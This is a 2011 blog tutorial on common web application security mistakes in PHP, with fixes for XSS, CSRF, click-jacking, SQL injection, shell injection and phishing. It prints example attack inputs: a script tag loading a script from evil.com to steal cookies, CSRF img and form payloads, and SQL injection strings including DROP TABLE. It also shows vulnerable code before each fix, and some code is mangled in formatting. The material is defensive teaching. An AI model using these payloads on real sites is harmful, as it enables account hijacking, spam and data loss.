# Common Security Mistakes in Web Applications

- **Blog:** Honey Vig Web Developer Ajax,Jquery, ASP, PHP, dotNET
- **Published:** 2011-11-10T20:49:00.000-08:00
- **Last updated:** 2014-10-13T07:11:07.298-07:00
- **Labels:** Cross Site scripting, Web Security, XSS
- **Original article:** [https://honeyvig.blogspot.com/2011/11/common-security-mistakes-in-web.html](https://honeyvig.blogspot.com/2011/11/common-security-mistakes-in-web.html)
- **Blogger post ID:** `6813092104092503930`

---

Web application developers today need to be skilled in a multitude of  disciplines.  It’s necessary to build an application that is user  friendly, highly performant, accessible and secure, all while executing  partially in an untrusted environment that you, the developer, have no  control over.  I speak, of course, about the User Agent.  Most commonly  seen in the form of a web browser, but in reality, one never really  knows what’s on the other end of the HTTP connection.

There are many things to worry about when it comes to **security on the Web**.  Is your site protected against denial of service attacks?  Is your user  data safe?  Can your users be tricked into doing things they would not  normally do?  Is it possible for an attacker to pollute your database  with fake data?  Is it possible for an attacker to gain unauthorized  access to restricted parts of your site?  Unfortunately, unless we’re  careful with the code we write, the answer to these questions can often  be one we’d rather not hear.

We’ll skip over denial of service attacks in this article, but take a  close look at the other issues.  To be more conformant with standard  terminology, we’ll talk about Cross-Site Scripting (XSS), Cross-Site  Request Forgery (CSRF), Phishing, Shell injection and SQL injection.   We’ll also assume **PHP** as the language of development,  but the problems apply regardless of language, and solutions will be  similar in other languages.

### 1. Cross-Site Scripting (XSS)

Cross-site scripting is an attack in which a user is tricked into  executing code from an attacker’s site (say evil.com) in the context of  our website (let’s call it www.mybiz.com).  This is a problem regardless  of what our website does, but the severity of the problem changes  depending on what our users can do on the site.  Let’s look at an  example.

Let’s say that our site allows the user to post cute little messages  for the world (or maybe only their friends) to see.  We’d have code that  looks something like this:

`1```

`2``  ``echo` `"$user said $message"``;`

`3``?>`

To read the message in from the user, we’d have code like this:

`1```

`2``  ``$user` `= ``$_COOKIE``[``'user'``];`

`3``  ``$message` `= ``$_REQUEST``[``'message'``];`

`4``  ``if``(``$message``) {`

`5``     ``save_message(``$user``, ``$message``);`

`6``  ``}`

`7``?>`

`8```"text"` `name=``"message"` `value=``""``>``

This works only as long as the user sticks to messages in plain text,  or perhaps a few safe HTML tags like ** or *.   We’re essentially trusting the user to only enter safe text.  An  attacker, though, may enter something like this:***

***

`1``Hi there...
<code class="string">"h++p://evil.com/bad-script.js"</code><code class="plain">>
`

(Note that I’ve changed http to h++p to prevent auto-linking of the URL).

When a user views this message on their own page, they load `bad-script.js` into their page, and that script could do anything it wanted, for example, it could steal the contents of `document.cookie`,  and then use that to impersonate the user and possibly send spam from  their account, or more subtly, change the contents of the HTML page to  do nasty things, possibly installing malware onto the reader’s computer.   Remember that `bad-script.js` now executes in the context of www.mybiz.com.

This happens because we’ve trusted the user more than we should.  If,  instead, we only allow the user to enter contents that are safe to  display on the page, we prevent this form of attack.  We accomplish this  using PHP’s [input_filter extension](http://www.php.net/manual/en/intro.filter.php).

We can change our PHP code to the following:

`01```

`02``  ``$user` `= filter_input(INPUT_COOKIE, ``'user'``,`

`03``                         ``FILTER_SANITIZE_SPECIAL_CHARS);`

`04``  ``$message` `= filter_input(INPUT_POST | INPUT_GET, ``'message'``,`

`05``                         ``FILTER_SANITIZE_SPECIAL_CHARS);`

`06``  ``if``(``$message``) {`

`07``     ``save_message(``$user``, ``$message``);`

`08``  ``}`

`09``?>`

`10```"text"` `name=``"message"` `value=``""``>``

Notice that we run the filter on the input and not just before  output.  We do this to protect against the situation where a new use  case may arise in the future, or a new programmer comes in to the  project, and forgets to **sanitize data** before printing  it out.  By filtering at the input layer, we ensure that we never store  unsafe data.  The side-effect of this is that if you have data that  needs to be displayed in a non-web context (e.g. a mobile text  message/pager message), then it may be unsuitably encoded.  You may need  further processing of the data before sending it to that context.

Now chances are that almost everything you get from the user is going  to be written back to the browser at some point, so it may be best to  just set the default filter to `FILTER_SANITIZE_SPECIAL_CHARS` by changing `filter.default` in your `php.ini` file.

PHP has many different input filters, and it’s important to use the  one most relevant to your data.  Very often an XSS creeps in because we  use `FILTER_SANITIZE_SPECIAL_CHARS` when we should have used `FILTER_SANITIZE_ENCODED` or `FILTER_SANITIZE_URL` or vice-versa. You should also carefully review any code that uses something like [`html_entity_decode`](http://www.php.net/html_entity_decode), because this could potentially open your code up for attack by undoing the encoding added by the input filter.

If a site is open to XSS attacks, then its users’ data is not safe.

### 2. Cross-Site Request Forgery (CSRF)

A CSRF (sometimes abbreviated as XSRF) is an attack where a malicious  site tricks our  visitors into carrying out an action on our site.   This can happen if a user logs in to a site that they use a lot (e.g.  e-mail, Facebook, etc.), and then visits a malicious site without first  logging out.  If the original site is susceptible to a CSRF attack, then  the malicious site can do evil things on the user’s behalf.  Let’s take  the same example as above.

Since our application reads in input either from POST data or from  the query string, an attacker could trick our user into posting a  message by including code like this on their website:

`1``<``img` `src``=``"http://www.mybiz.com/post_message?message=Cheap+medicine+at+h++p://evil.com/"`

`2``     ``style``=``"position:absolute;left:-999em;"``>`

Now all the attacker needs to do, is get users of mybiz.com to visit  their site.  This is fairly easily accomplished by, for example, hosting  a game, or pictures of cute baby animals.  When the user visits the  attacker’s site, their browser sends a GET request to *www.mybiz.com/post_message*.  Since the user is still logged in to www.mybiz.com, the browser sends  along the user’s cookies, thereby posting an advertisement for *cheap medicine* to all the user’s friends.

Simply changing our code to only accept submissions via POST doesn’t  fix the problem.  The attacker can change the code to something like  this:

`1``<``iframe` `name``=``"pharma"` `style``=``"display:none;"``>`iframe``>``

`2``<``form` `id``=``"pform"`

`3``      ``action``=``"h++[p://www.mybiz.com/post_message](p://www.mybiz.com/post_message)"`

`4``      ``method``=``"POST"`

`5``      ``target``=``"pharma"``>`

`6``<``input` `type``=``"hidden"` `name``=``"message"` `value``=``"Cheap medicine at ..."``>`

`7```form``>``

`8``<``script``>document.getElementById('pform').submit();`script``>``

Which will POST the form back to www.mybiz.com.

The correct way to to protect against a CSRF is to use a single use  token tied to the user.  This token can only be issued to a signed in  user, and is based on the user’s account, a secret salt and possibly a  timestamp.  When the user submits the form, this **token needs to be validated**.   This ensures that the request originated from a page that we control.   This token only needs to be issued when a form submission can do  something on behalf of the user, so there’s no need to use it for  publicly accessible read-only data.  The token is sometimes referred to  as a *nonce*.

There are several different ways to generate a nonce.  For example, have a look at the [`wp_create_nonce`](http://core.trac.wordpress.org/browser/trunk/wp-includes/pluggable.php#L1268), [`wp_verify_nonce`](http://core.trac.wordpress.org/browser/trunk/wp-includes/pluggable.php#L1238) and [`wp_salt`](http://core.trac.wordpress.org/browser/trunk/wp-includes/pluggable.php#L1287) functions in the [WordPress source code](http://core.trac.wordpress.org/browser/trunk/).  A simple nonce may be generated like this:

`1```

`2``function` `get_nonce() {`

`3``  ``return` `md5(``$salt` `. ``":"`  `. ``$user` `. ``":"`  `. ``ceil``(time()/86400));`

`4``}`

`5``?>`

The timestamp we use is the current time to an accuracy of 1 day  (86400 seconds), so it’s valid as long as the action is executed within a  day of requesting the page.  We could reduce that value for more  sensitive actions (like password changes or account deletion).  It  doesn’t make sense to have this value larger than the session timeout  time.

An alternate method might be to generate the nonce without the  timestamp, but store it as a session variable or in a server side  database along with the time when the nonce was generated.  That makes  it harder for an attacker to generate the nonce by guessing the time  when it was generated.

`1```

`2``function` `get_nonce() {`

`3``  ``$nonce` `= md5(``$salt` `. ``":"`  `. ``$user``);`

`4``  ``$_SESSION``[``'nonce'``] = ``$nonce``;`

`5``  ``$_SESSION``[``'nonce_time'``] = time();`

`6``  ``return` `$nonce``;`

`7``}`

`8``?>`

We use this nonce in the input form, and when the form is submitted,  we regenerate the nonce or read it out of the session variable and  compare it with the submitted value.  If the two match, then we allow  the action to go through.  If the nonce has timed out since it was  generated, then we reject the request.

`1```

`2``  ``if``(!verify_nonce(``$_POST``[``'nonce'``])) {`

`3``     ``header(``"HTTP/1.1 403 Forbidden"``, true, 403);`

`4``     ``exit``();`

`5``  ``}`

`6``  ``// proceed normally`

`7``?>`

This protects us from the CSRF attack since the attacker’s website cannot generate our nonce.

If you don’t use a nonce, your user can be tricked into doing things  they would not normally do. Note that even if you do use a nonce, you  may still be susceptible to a click-jacking attack.

### 3. Click-Jacking

While not on the [OWASP top ten list for 2010](http://www.owasp.org/index.php/Category:OWASP_Top_Ten_Project),  click-jacking has gained recent fame due to attacks against Twitter and  Facebook, both of which spread very quickly due to the social nature of  these platforms.

Now since we use a nonce, we’re protected against CSRF attacks,  however, if the user is tricked into clicking the submit link  themselves, then the nonce won’t protect us.  In this kind of attack,  the attacker includes our website in an iframe on their own website.   The attacker doesn’t have control over our page, but they do control the  `iframe` element.  They use CSS to set the iframe’s opacity  to 0, and then use JavaScript to move it around such that the submit  button is always under the user’s mouse.  This was the technique used on  the [Facebook Like button click-jack attack](http://erickerr.com/like-clickjacking).

Frame busting appears to be the most obvious way to protect against this, however it isn’t fool proof.  For example, adding the `security="restricted"` attribute to an iframe will stop any frame busting code from working in Internet Explorer, and there are [ways](http://coderrr.wordpress.com/2009/02/13/preventing-frame-busting-and-click-jacking-ui-redressing/) to prevent frame busting in Firefox as well.

A better way might be to make your submit button disabled by default  and then use JavaScript to enable it once you’ve determined that it’s  safe to do so.  In our example above, we’d have code like this:

`1``<``input` `type``=``"text"` `name``=``"message"` `value="">`

`2``<``input` `id``=``"msg_btn"` `type``=``"submit"` `disabled``=``"true"``>`

`3``<``script` `type``=``"text/javascript"``>`

`4``if(top == self) {`

`5``   ``document.getElementById("msg_btn").disabled=false;`

`6``}`

`7```script``>``

This way we ensure that the submit button cannot be clicked on unless  our page runs in a top level window.  Unfortunately, this also means  that users with JavaScript disabled will also be unable to click the  submit button.

### 4. SQL Injection

In this kind of an attack, the attacker exploits insufficient input  validation to gain shell access on your database server.  XKCD has a  humorous take on SQL injection:

[![http://xkcd.com/327/](http://coding.smashingmagazine.com/wp-content/uploads/2010/10/sql.png)](http://xkcd.com/327/)

*[Full image](http://xkcd.com/327/) (from xkcd)*

Let’s go back to the example we have above.  In particular, let’s look at the `save_message()` function.

`01```

`02``function` `save_message(``$user``, ``$message``)`

`03``{`

`04``  ``$sql` `= "INSERT INTO Messages (`

`05``            ``user, message`

`06``          ``) VALUES (`

`07``            ``'$user'``, ``'$message'`

`08``          ``)";`

`09` 

`10``  ``return` `mysql_query(``$sql``);`

`11``}`

`12``?>`

The function is oversimplified here, but it exemplifies the problem.  The attacker could enter something like

`1``test');DROP TABLE Messages;--`

When this gets passed to the database, it could end up dropping the `Messages`  table, causing you and your users a lot of grief.  This kind of an  attack calls attention to the attacker, but little else.  It’s far more  likely for an attacker to use this kind of attack to insert spammy data  on behalf of other users.  Consider this message instead:

`1``test``'), ('``user2``', '``Cheap medicine at ...``'), ('``user3``', '``Cheap medicine at ...`

Here the attacker has successfully managed to insert spammy messages into the comment streams from `user2` and `user3`  without needing access to their accounts.  The attacker could also use  this to download your entire user table that possibly includes  usernames, passwords and email addresses.

Fortunately, we can use prepared statements to get around this problem.  In PHP, the [PDO abstraction layer](http://www.php.net/manual/en/class.pdo.php)  makes it easy to use prepared statements even if your database itself  doesn’t support them.  We could change our code to use PDO.

`01```

`02``function` `save_message(``$user``, ``$message``)`

`03``{`

`04``  ``// $dbh is a global database handle`

`05``  ``global` `$dbh``;`

`06` 

`07``  ``$stmt` `= ``$dbh``->prepare('`

`08``                     ``INSERT INTO Messages (`

`09``                          ``user, message`

`10``                     ``) VALUES (`

`11``                          ``?, ?`

`12``                     ``)');`

`13``  ``return` `$stmt``->execute(``array``(``$user``, ``$message``));`

`14``}`

`15``?>`

This protects us from SQL injection by correctly making sure that everything in `$user` goes into the `user` field and everything in `$message` goes into the `message` field even if it contains database meta characters.

There are cases where it’s hard to use prepared statements.  For example, if you have a list of values in an `IN`  clause.  However, since our SQL statements are always generated by  code, it is possible to first determine how many items need to go into  the `IN` clause, and add as many `?` placeholders instead.

### 5. Shell Injection

Similar to SQL injection, the attacker tries to craft an input string  to gain shell access to your web server.  Once they have shell access,  they could potentially do a lot more.  Depending on access privileges,  they could add JavaScript to your HTML pages, or gain access to other  internal systems on your network.

Shell injection can take place whenever you pass untreated user input to the shell, for example by using the [`system()`](http://www.php.net/manual/en/function.system.php), [`exec()`](http://www.php.net/manual/en/function.exec.php) or [````](http://www.php.net/manual/en/language.operators.execution.php) commands.  There may be more functions depending on the language you use when building your web app.

The solution is the same for XSS attacks.  You need to validate and  sanitize all user inputs appropriately for where it will be used.  For  data that gets written back into an HTML page, we use PHP’s `input_filter()` function with the FILTER_SANITIZE_SPECIAL_CHARS flag.  For data that gets passed to the shell, we use the [`escapeshellcmd()`](http://www.php.net/manual/en/function.escapeshellcmd.php) and [`escapeshellarg()`](http://www.php.net/manual/en/function.escapeshellarg.php) functions.  It’s also a good idea to **validate the input**  to make sure it only contains a whitelist of characters.  Always use a  whitelist instead of a blacklist.  Attackers find inventive ways of  getting around a blacklist.

If an attacker can gain shell access to your box, all bets are off.   You may need to wipe everything off that box and reimage it.  If any  passwords or secret keys were stored on that box (in configuration files  or source code), they will need to be changed at all locations where  they are used.  This could prove quite costly for your organization.

### 6. Phishing

Phishing is the process where an attacker tricks your users into  handing over their login credentials.  The attacker may create a page  that looks exactly like your login page, and ask the user to log in  there by sending them a link via e-mail, IM, Facebook, or something  similar.  Since the attacker’s page looks identical to yours, the user  may enter their login credentials without realizing that they’re on a  malicious site.  The primary method to protect your users from phishing  is user training, and there are a few things that you could do for this  to be effective.

- Always **serve your login page over SSL**.  This  requires more server resources, but it ensures that the user’s browser  verifies that the page isn’t being redirected to a malicious site.

- Use one and only one URL for user log in, and make it short and easy to recognize.  For our example website, we could use `https://login.mybiz.com`  as our login URL.  It’s important that when the user sees a login form  for our website, they also see this URL in the URL bar.  That trains  users to be suspicious of login forms on other URLs

- Do not allow partners to ask your users for their credentials on  your site.  Instead, if partners need to pull user data from your site,  provide them with an OAuth based API.  This is also known as [the Password Anti-Pattern](http://www.designingsocialinterfaces.com/patterns.wiki/index.php?title=The_Password_Anti-Pattern).

- Alternatively, you could use something like a sign-in image that  some websites are starting to use (e.g. Bank of America, Yahoo!).  This  is an image that the user selects on your website, that only the user  and your website know about.  When the user sees this image on the login  page, they know that this is the right page.  Note that if you use a  sign-in seal, you should also use frame busting to make sure an attacker  cannot embed your sign-in image page in their phishing page using an  iframe.

If a user is trained to hand over their password to anyone who asks for it, then their data isn’t safe.

### Summary

While we’ve covered a lot in this article, it still only skims the  surface of web application security.  Any developer interested in  building truly secure applications has to be on top of their game at all  times.  Stay up to date with various security related mailing lists,  and make sure all developers on your team are clued in.  Sometimes it  may be necessary to sacrifice features for security, but the alternative  is far scarier.

Finally, I’d like to thank the Yahoo! Paranoids for all their help in writing this article.

### Further Reading

- [OWASP Top 10 security risks](http://www.owasp.org/index.php/Top_10_2010-Main)

- [XSS](http://en.wikipedia.org/wiki/Cross-site_scripting)

- [CSRF](http://en.wikipedia.org/wiki/Cross-site_request_forgery)

- [Phishing](http://en.wikipedia.org/wiki/Phishing)

- [Code injection](http://en.wikipedia.org/wiki/Code_injection)

- [PHP’s input filters](http://php.net/manual/en/book.filter.php)

- [Password anti-pattern](http://www.designingsocialinterfaces.com/patterns.wiki/index.php?title=The_Password_Anti-Pattern)

- [OAuth](http://oauth.net/)

- [Facebook Like button click-jacking](http://mashable.com/2010/05/31/facebook-like-worm-clickjack/)

- [Anti-anti frame-busting](http://coderrr.wordpress.com/2009/06/18/anti-anti-frame-busting/)

- The [Yahoo! Security Center](http://security.yahoo.com/) also has articles on how users can protect themselves online.

***

---

_Archived from the public Blogger feed. The original Blogger article remains the canonical source._
